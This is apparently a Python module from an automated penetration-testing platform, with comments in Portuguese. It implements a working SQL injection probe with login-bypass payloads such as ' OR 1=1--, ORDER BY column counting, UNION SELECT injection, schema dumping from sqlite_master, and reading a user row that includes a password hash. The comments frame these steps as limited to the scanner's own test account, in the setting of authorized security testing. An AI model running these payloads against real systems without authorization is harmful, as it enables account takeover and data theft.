"""sqli_deep_probe.py — SQLi além da detecção: bypass com identidade e
extração com prova.

O exploit_sqli existente para em "acesso, sem extração" (guardrail
[[feedback_destructive_db]]: nunca extrair dados de terceiros). Este probe
aprofunda sem cruzar essa linha:

  1. LOGIN BYPASS com prova de identidade — a resposta do bypass revela QUEM
     o atacante virou (email/role/token da vítima). Isso já é extração de
     impacto, capturada como evidência.
  2. UNION com marcador refletido — confirma injeção com contagem de colunas
     provada (ORDER BY crescente até erro).
  3. SCHEMA MAPPING (permitido pelo guardrail) — tabelas e CREATE SQL via
     sqlite_master/information_schema.
  4. PROOF-OF-READ apenas com dados PRÓPRIOS — lê a linha da conta descartável
     que a própria plataforma registrou (identity_provisioning). Demonstra
     leitura arbitrária sem exfiltrar dado de terceiro.

Read-only em espírito: nenhum INSERT/UPDATE/DELETE/DROP é emitido.
"""
from __future__ import annotations

import json
import re
from typing import Any

import httpx

_TIMEOUT = httpx.Timeout(connect=6.0, read=12.0, write=6.0, pool=6.0)

_SQL_ERR = re.compile(
    r"(?i)(sql syntax|you have an error in your sql|sqlite3?::|SQLITE_ERROR|"
    r"unrecognized token|near \".*\": syntax error|unclosed quotation mark|"
    r"ORA-\d{4,5}|PostgreSQL.*ERROR|Microsoft OLE DB|sqlstate)")

_LOGIN_BYPASS_PAYLOADS = (
    "' OR 1=1--", "' OR 1=1-- -", "' OR '1'='1'--", "admin'--", "' OR 1=1#",
)
_QUOTE_PREFIXES = ("'", "')", "'))")
_MARKER = "skd9x7"
_MAX_COLUMNS = 12
_EMAILISH_TABLE = re.compile(r"user|account|customer|member", re.I)


def _union_select(prefix: str, columns: list[str], source: str = "") -> str:
    return f"{prefix} UNION SELECT {','.join(columns)}{source}-- "


def _order_by_probe(request, url: str, param: str, value: str) -> tuple[int, str]:
    """Descobre nº de colunas: ORDER BY crescente até erro SQL. Retorna
    (colunas, prefixo de quoting que funcionou)."""
    for prefix in _QUOTE_PREFIXES:
        baseline_status, baseline_body = request(url, param, value)
        if _SQL_ERR.search(baseline_body or ""):
            continue  # baseline já quebra — prefixo errado
        last_ok = 0
        for n in range(1, _MAX_COLUMNS + 2):
            status, body = request(url, param, f"{value}{prefix} ORDER BY {n}-- ")
            if status >= 500 or _SQL_ERR.search(body or ""):
                break
            last_ok = n
        if last_ok >= 1:
            return last_ok, prefix
    return 0, ""


def _extract_table_names(body: str) -> list[str]:
    names = []
    for match in re.finditer(r'"name"\s*:\s*"([^"]+)"', body or ""):
        names.append(match.group(1))
    if not names:
        for match in re.finditer(r"(?i)(?:table[_ ]name|name)\W{1,4}([A-Za-z_][\w]{2,40})", body or ""):
            names.append(match.group(1))
    seen, out = set(), []
    for name in names:
        if name.lower() not in seen and not name.lower().startswith("sqlite_"):
            seen.add(name.lower())
            out.append(name)
    return out[:25]


def verify_sqli_deep(
    login_url: str,
    search_url: str,
    param: str,
    *,
    own_email: str = "",
    login_field_map: dict[str, str] | None = None,
    request_fn: Any = None,
) -> dict[str, Any]:
    """request_fn(kind, ...) injetável: request_fn("login", url, payload) ->
    (status, body); request_fn("get", url, param, value) -> (status, body)."""
    result: dict[str, Any] = {"findings": [], "attempts": 0}

    def _default_login(url: str, payload: dict):
        with httpx.Client(timeout=_TIMEOUT, verify=False, follow_redirects=False) as client:
            resp = client.post(url, json=payload)
            return resp.status_code, resp.text or ""

    def _default_get(url: str, param_name: str, value: str):
        with httpx.Client(timeout=_TIMEOUT, verify=False, follow_redirects=True) as client:
            resp = client.get(url, params={param_name: value})
            return resp.status_code, resp.text or ""

    login_request = (lambda url, payload: request_fn("login", url, payload)) if request_fn else _default_login
    get_request = (lambda url, p, v: request_fn("get", url, p, v)) if request_fn else _default_get

    # 1) LOGIN BYPASS com prova de identidade
    if login_url:
        user_field = (login_field_map or {}).get("user", "email")
        pass_field = (login_field_map or {}).get("password", "password")
        status_base, body_base = login_request(login_url, {user_field: "nobody@example.invalid", pass_field: "wrong"})
        result["attempts"] += 1
        for payload_sql in _LOGIN_BYPASS_PAYLOADS:
            status, body = login_request(login_url, {user_field: payload_sql, pass_field: "x"})
            result["attempts"] += 1
            if status not in range(200, 300) or status == status_base and body == body_base:
                continue
            token = ""
            identity = ""
            try:
                parsed = json.loads(body)
                auth = parsed.get("authentication") if isinstance(parsed, dict) else None
                if isinstance(auth, dict):
                    token = str(auth.get("token") or "")
                    identity = str(auth.get("umail") or "")
            except Exception:  # noqa: BLE001
                pass
            if token or (identity and identity not in body_base):
                result["findings"].append({
                    "kind": "sqli_login_bypass_identity",
                    "endpoint": login_url,
                    "severity": "critical",
                    "evidence": (
                        f"Bypass de login por SQLi com `{payload_sql}` → servidor autenticou como "
                        f"{identity or 'identidade desconhecida'} e emitiu token válido "
                        f"({token[:40]}…). A resposta vaza a identidade da vítima — prova de "
                        f"impacto sem nenhuma credencial."
                    ),
                })
                break

    # 2-4) UNION: contagem de colunas → marcador refletido → schema + own-row
    if search_url and param:
        columns, prefix = _order_by_probe(get_request, search_url, param, "test")
        result["attempts"] += _MAX_COLUMNS
        if columns and prefix:
            # Literais em TODAS as colunas (nada de NULL): apps que mapeiam o
            # resultado para um modelo (Juice Shop → Product) quebram com NULL
            # e devolvem uma página de erro que ecoa a URL — o que geraria
            # falso positivo no marcador. A confirmação exige status < 400.
            union_cols = ["'x'"] * columns
            union_cols[0] = f"'{_MARKER}'"
            if columns > 1:
                union_cols[1] = f"'{_MARKER}'"
            status, body = get_request(search_url, param, _union_select(f"x{prefix}", union_cols))
            result["attempts"] += 1
            if status < 400 and _MARKER in (body or ""):
                result["findings"].append({
                    "kind": "sqli_union_confirmed",
                    "endpoint": search_url,
                    "severity": "high",
                    "evidence": (
                        f"UNION SQLi confirmada em `{param}` ({columns} colunas, quoting {prefix!r}): "
                        f"marcador {_MARKER!r} refletido na resposta — injeção de query completa, "
                        f"não só erro/diferencial."
                    ),
                })
                # 3) schema mapping (guardrail-permitido)
                schema_cols = list(union_cols)
                schema_cols[1 if columns > 1 else 0] = "name"
                if columns > 2:
                    schema_cols[2] = "sql"
                status_s, body_s = get_request(
                    search_url, param,
                    _union_select(f"x{prefix}", schema_cols, " FROM sqlite_master WHERE type='table'"),
                )
                result["attempts"] += 1
                tables = _extract_table_names(body_s) if status_s < 400 else []
                if tables:
                    result["findings"].append({
                        "kind": "sqli_schema_mapped",
                        "endpoint": search_url,
                        "severity": "high",
                        "tables": tables[:50],
                        "evidence": (
                            f"Schema extraído via UNION (sqlite_master): {len(tables)} tabelas "
                            f"({', '.join(tables[:10])}). Mapeamento de estrutura permitido pelo "
                            f"guardrail; nenhum dado de linha de terceiros extraído."
                        ),
                    })
                    result["tables"] = tables
                    # 4) proof-of-read SÓ com a conta própria — tenta variantes
                    # de WHERE (case do email, prefixo) porque o registro pode ter
                    # normalizado o endereço.
                    if own_email:
                        user_table = next((t for t in tables if _EMAILISH_TABLE.search(t)), "")
                        if user_table:
                            local_part = own_email.split("@", 1)[0].replace("'", "")
                            safe_email = own_email.replace("'", "")
                            where_variants = (
                                f"email='{safe_email}'",
                                f"lower(email)='{safe_email.lower()}'",
                                f"email LIKE '{local_part}%'",
                            )
                            for where in where_variants:
                                read_cols = ["'x'"] * columns
                                read_cols[1 if columns > 1 else 0] = "email"
                                if columns > 2:
                                    read_cols[2] = "password"  # hash da PRÓPRIA conta
                                status_r, body_r = get_request(
                                    search_url, param,
                                    _union_select(f"x{prefix}", read_cols, f" FROM {user_table} WHERE {where}"),
                                )
                                result["attempts"] += 1
                                if status_r < 400 and safe_email in (body_r or ""):
                                    hash_note = (
                                        " incluindo o hash da senha"
                                        if columns > 2 and re.search(r"\b[0-9a-f]{32}\b", body_r or "", re.I)
                                        else ""
                                    )
                                    result["findings"].append({
                                        "kind": "sqli_own_row_read",
                                        "endpoint": search_url,
                                        "severity": "critical",
                                        "evidence": (
                                            f"Leitura arbitrária provada com dado PRÓPRIO: a linha da conta "
                                            f"descartável {safe_email} foi lida de `{user_table}` via UNION "
                                            f"(filtro `{where}`){hash_note}. Se lê a nossa linha, lê qualquer "
                                            f"linha — capacidade de extração demonstrada sem exfiltrar terceiros."
                                        ),
                                    })
                                    break
    if not result["findings"]:
        result["note"] = "sem bypass de login nem UNION explorável. Não comprovado."
    return result


def resolve_sqli_surface(db, job) -> tuple[str, str, str]:
    """Resolve (login_url, search_url, param) a partir do inventário ofensivo.

    Compartilhado entre o probe python (run_sqli_deep_for_scan) e a prova de
    exfiltração via Kali/sqlmap (sqli_exfiltration_proof).
    """
    from app.models.models import OffensiveEndpoint

    endpoints = (
        db.query(OffensiveEndpoint)
        .filter(OffensiveEndpoint.scan_job_id == job.id)
        .order_by(OffensiveEndpoint.id.asc())
        .limit(400)
        .all()
    )
    from urllib.parse import parse_qs, urlparse

    # O inventário pode registrar só GETs (crawl) — o probe emite o próprio
    # POST, então o que importa é o PATH canônico, não o método registrado.
    login_candidates: list[tuple[int, str]] = []
    parameterized: list[tuple[str, str]] = []
    search_like: list[str] = []
    for ep in endpoints:
        url = str(getattr(ep, "url", "") or "")
        method = str(getattr(ep, "method", "GET") or "GET").upper()
        if re.search(r"login|signin", url, re.I) and not re.search(r"saveloginip|last-login|login-ip", url, re.I):
            score = (2 if method == "POST" else 0) + (
                3 if re.search(r"/user/login|/auth/login|/login$|/signin$", url, re.I) else 0
            )
            login_candidates.append((score, url))
        if method == "GET":
            query = parse_qs(urlparse(url).query)
            if query:
                parameterized.append((url, sorted(query.keys())[0]))
            elif re.search(r"search|products|find|filter|items|catalog", url, re.I):
                search_like.append(url.split("?", 1)[0])
    login_candidates.sort(key=lambda row: -row[0])
    login_url = login_candidates[0][1] if login_candidates else ""

    search_url = ""
    param = ""
    if parameterized:
        preferred = next(
            ((u, p) for u, p in parameterized if re.search(r"search|products|find|query|items|list", u, re.I)),
            parameterized[0],
        )
        search_url, param = preferred[0].split("?", 1)[0], preferred[1]
    if not search_url and search_like:
        # Fallback ativo e limitado: prova candidatos de parâmetro comuns em
        # endpoint com cara de busca (2 requests por candidato no máximo).
        for url in search_like[:3]:
            for cand in ("q", "query", "search", "term", "filter"):
                try:
                    with httpx.Client(timeout=_TIMEOUT, verify=False, follow_redirects=True) as client:
                        resp = client.get(url, params={cand: "test"})
                    if resp.status_code < 500:
                        search_url, param = url, cand
                        break
                except Exception:  # noqa: BLE001
                    continue
            if search_url:
                break
    return login_url, search_url, param


def run_sqli_deep_for_scan(db, job, *, execution_context: str = "external") -> dict:
    """Coleta login + endpoint de busca do inventário + email da conta própria
    (self-registered) + persiste via gated pipeline."""
    login_url, search_url, param = resolve_sqli_surface(db, job)
    result: dict[str, Any] = {"skipped": True, "login_url": login_url, "search_url": search_url}
    if not login_url and not search_url:
        result["reason"] = "no_sqli_surface"
        return result

    own_email = ""
    try:
        from app.models.models import ScanIdentity

        row = (
            db.query(ScanIdentity)
            .filter(ScanIdentity.scan_job_id == job.id, ScanIdentity.username_ref.isnot(None))
            .first()
        )
        own_email = str(getattr(row, "username_ref", "") or "") if row else ""
    except Exception:
        pass

    res = verify_sqli_deep(login_url, search_url, param, own_email=own_email)
    result = {**result, **res, "skipped": False}
    created = 0
    if res.get("findings"):
        raw = [{
            "title": f"SQLi profunda ({f['kind']}): {f['endpoint'][:100]}",
            "severity": f.get("severity", "high"),
            "risk_score": 9 if f.get("severity") == "critical" else 7,
            "details": {
                "tool": "sqli_deep_probe", "asset": f.get("endpoint"), "matched_at": f.get("endpoint"),
                "kind": f.get("kind"), "tables": f.get("tables") or [],
                "evidence": f.get("evidence"), "owasp_category": "A03:2021 Injection",
                "verification_status": "confirmed", "vuln_family": "sql_injection",
                "execution_context": str(execution_context or "external"),
                "discovery_method": "login bypass com identidade + UNION com marcador + schema mapping + own-row read",
            },
        } for f in res["findings"]]
        try:
            from app.services.findings_extractor import persist_finding_dicts

            created = persist_finding_dicts(
                db, job, raw, default_tool="sqli_deep_probe",
                default_target=str(getattr(job, "target_query", "") or ""), source_item=None,
            )
        except Exception:
            pass
    result["findings_created"] = created
    return result
